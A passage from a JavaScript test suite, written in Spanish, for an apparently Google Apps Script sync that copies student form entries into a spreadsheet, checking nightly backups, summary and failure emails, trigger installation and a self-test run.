  raiz.createFolder("en curso 2026-01-01"); raiz.createFolder("Mis cosas");
  g.llamar("noche");
  const quedan = raiz.dentro.filter((c) => !c.papelera).map((c) => c.nombre);
  assert.equal(quedan.filter((n) => /^\d/.test(n)).length, 30);
  assert.ok(quedan.includes("Mis cosas") && !quedan.some((n) => n.startsWith("en curso")));
  g.averia = (o) => (o === "leer_tabla" ? "antes" : null);
  g.correos.length = 0;
  assert.throws(() => g.llamar("noche"));
  assert.match(g.correos[0].cuerpo, /copia de seguridad de esta noche ha fallado/);
  assert.equal(raiz.dentro.filter((c) => !c.papelera && /^\d/.test(c.nombre)).length, 30);
});

test("el correo de resumen: uno, y solo cuando hay algo nuevo", async () => {
  dentro("delete from privado.entradas_rechazadas; insert into privado.entradas_rechazadas (correo) values ('fuera@example.com')");
  const g = nuevo({ ponderacion: [PONDERACION[0], ["A3", "B", 1, "app:Raro", 6, "", ""]] });
  g.llamar("pasar"); g.llamar("noche"); g.llamar("pasar"); g.llamar("noche");
  assert.equal(g.correos.length, 1);
  assert.match(g.correos[0].cuerpo, /fuera@example\.com[\s\S]*app:Raro/);
  await comoAlumno(await entrar("visitante"), "entrar", {});
  g.llamar("noche");
  assert.equal(g.correos.length, 2);
  assert.match(g.correos[1].cuerpo, /visitante@/); assert.doesNotMatch(g.correos[1].cuerpo, /fuera@|app:Raro/);
});

test("si deja de funcionar, un solo correo al cabo de una hora", () => {
  const g = nuevo();
  g.averia = () => "antes";
  const falla = () => assert.throws(() => g.llamar("pasar"));
  falla(); falla();
  assert.equal(g.correos.length, 0);
  g.propiedades.FALLA_DESDE = String(Date.now() - 3700000);
  falla(); falla();
  assert.equal(g.correos.length, 1);
  assert.ok(!g.correos[0].cuerpo.includes(LLAVE));
  g.averia = () => null;
  g.llamar("pasar");
  assert.equal(g.propiedades.FALLA_DESDE, undefined);
});

test("la ficha de un alumno borrado no se escribe, y se avisa", async () => {
  await hacer(F.blas);
  dentro("delete from privado.personas where correo = 'blas@example.com'");
  const g = nuevo();
  g.llamar("pasar");
  assert.equal(filas(g).length, 0);
  assert.match(g.propiedades.AVISOS, /Una ficha terminada no puede pasar/);
});

test("instalar pone los dos relojes una sola vez, y quitar los para", () => {
  const g = nuevo();
  g.disparadores.push({ f: "ajeno", getHandlerFunction: () => "ajeno" });
  g.llamar("instalar"); g.llamar("instalar");
  assert.deepEqual(g.disparadores.map((t) => t.f), ["ajeno", "pasar", "noche"]);
  g.llamar("quitar");
  assert.deepEqual(g.disparadores.map((t) => t.f), ["ajeno"]);
  assert.throws(() => nuevo({ propiedades: { HOJA: "la-hoja" } }).llamar("instalar"), /Falta la llave/);
});

test("la prueba que se hace en Google corre entera", async () => {
  nuevo().llamar("pasar");
  for (let i = 0; i < 6; i++) await hacer(F.ana);
  dentro("delete from privado.entradas_rechazadas; insert into privado.entradas_rechazadas (correo) values ('fuera@example.com')");
  const g = google({ datos: DATOS, hojas: [], propiedades: { LLAVE }, conPruebas: true });
  g.tarde = true;
  assert.throws(() => g.llamar("probarTodo"), /Pulsa Ejecutar otra vez/);
  for (const vez of [1, 2]) {
    if (vez === 2) for (let i = 0; i < 6; i++) await hacer(F.ana);      // repetirla usa la misma hoja
    g.dicho.length = 0;
    g.llamar("probarTodo");
    const informe = g.dicho.at(-1);
    assert.doesNotMatch(informe, /MAL/, informe);
    assert.equal(informe.match(/^BIEN/gm).length, 9, informe);
    assert.ok(!informe.includes(LLAVE));
  }
  assert.equal(g.libros.length, 1);
  assert.throws(() => google({ datos: DATOS, hojas: [new Hoja("Form Responses 1", [CABECERA])], propiedades: { LLAVE, HOJA: "la-hoja" }, conPruebas: true }).llamar("probarTodo"), /No he tocado nada/);
});
